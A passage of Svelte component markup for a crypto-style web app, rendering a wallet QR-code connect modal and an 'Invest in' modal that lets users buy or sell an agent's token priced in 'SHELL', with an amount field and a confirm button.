    <div class="modal-overlay" role="button" tabindex="0" on:click={(e) => { if (e.target === e.currentTarget) closeWalletQr(); }} on:keydown={(e) => e.key === 'Escape' && closeWalletQr()}>
      <div class="modal-content" role="dialog" aria-modal="true" style="text-align:center;">
        <button class="close-btn" on:click={closeWalletQr} aria-label="Close modal">
          <svg xmlns="http://www.w3.org/2000/svg" width="16" height="16" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round">
            <path d="M6 9l6 6 6-6"></path>
          </svg>
        </button>
        <h2 class="modal-title">Connect with {qrWalletName}</h2>
        <p style="color:var(--text-secondary); font-size:13px; margin-bottom:16px;">
          Scan this code with your phone's camera to open this site in the {qrWalletName} app.
        </p>
        <div style="display:flex; justify-content:center; margin-bottom:16px;">
          <img src={qrImageUrl} alt="{qrWalletName} QR code" width="240" height="240" style="border-radius:12px; background:#fff; padding:8px;" />
        </div>
      </div>
    </div>
  {/if}

  <!-- Invest Modal -->
  {#if isInvestModalOpen}
    <div class="modal-overlay" role="button" tabindex="0" on:click={(e) => { if (e.target === e.currentTarget) closeInvest(); }} on:keydown={(e) => e.key === 'Escape' && closeInvest()}>
      <div class="modal-content" role="dialog" aria-modal="true">
        <button class="close-btn" on:click={closeInvest} aria-label="Close modal">
          <svg xmlns="http://www.w3.org/2000/svg" width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.5" stroke-linecap="round" stroke-linejoin="round">
            <line x1="18" y1="6" x2="6" y2="18"></line>
            <line x1="6" y1="6" x2="18" y2="18"></line>
          </svg>
        </button>
        <h2 class="modal-title">Invest in {selectedAgent.name}</h2>

        <div style="display: flex; gap: 8px; margin-bottom: 20px; background-color: rgba(0,0,0,0.2); padding: 4px; border-radius: var(--radius);">
          <button style="flex: 1; border: none; padding: 8px; border-radius: calc(var(--radius) - 2px); font-family: var(--font-main); font-weight: 500; cursor: pointer; background-color: {investType === 'Buy' ? 'var(--accent)' : 'transparent'}; color: {investType === 'Buy' ? '#000' : 'var(--text-secondary)'}; transition: all 0.2s;" on:click={() => investType = 'Buy'}>Buy</button>
          <button style="flex: 1; border: none; padding: 8px; border-radius: calc(var(--radius) - 2px); font-family: var(--font-main); font-weight: 500; cursor: pointer; background-color: {investType === 'Sell' ? 'var(--accent)' : 'transparent'}; color: {investType === 'Sell' ? '#000' : 'var(--text-secondary)'}; transition: all 0.2s;" on:click={() => investType = 'Sell'}>Sell</button>
        </div>

        <div style="margin-bottom: 20px;">
          <div style="display: flex; justify-content: space-between; margin-bottom: 6px; font-size: 13px; color: var(--text-secondary);">
            <span>Price</span>
            <span style="font-family: 'Space Grotesk', sans-serif; font-weight: 500; color: #fff;">{selectedAgent.price.toFixed(2)} SHELL</span>
          </div>
        </div>

        <div style="margin-bottom: 20px;">
          <label for="invest-amount-input" style="display: block; margin-bottom: 6px; font-size: 11px; color: var(--text-muted); text-transform: uppercase;">Amount</label>
          <input id="invest-amount-input" type="number" placeholder="0.0" class="invest-input" bind:value={investAmount} />
        </div>

        <div style="margin-bottom: 20px; padding: 12px; background-color: rgba(0,0,0,0.20); border-radius: var(--radius); border: 1px solid var(--border-color);">
          <div style="display: flex; justify-content: space-between; font-size: 13px;">
            <span>Total:</span>
            <span style="font-family: 'Space Grotesk', sans-serif; font-size: 14px; font-weight: 600; color: var(--accent);">
              {((parseFloat(investAmount) || 0) * selectedAgent.price).toFixed(2)} SHELL
            </span>
          </div>
        </div>

        {#if !isConnected}
          <button class="btn btn-accent" style="width: 100%; padding: 12px; opacity: 0.5;" on:click={() => { closeInvest(); openWalletModal(); }}>
            Connect Wallet to {investType}
          </button>
        {:else}
          <button class="btn btn-accent" style="width: 100%; padding: 12px;" disabled={isProcessing} on:click={handleTransaction}>
            {#if isProcessing}Processing...{:else}Confirm {investType}{/if}
          </button>
        {/if}
      </div>
    </div>
  {/if}
</div>
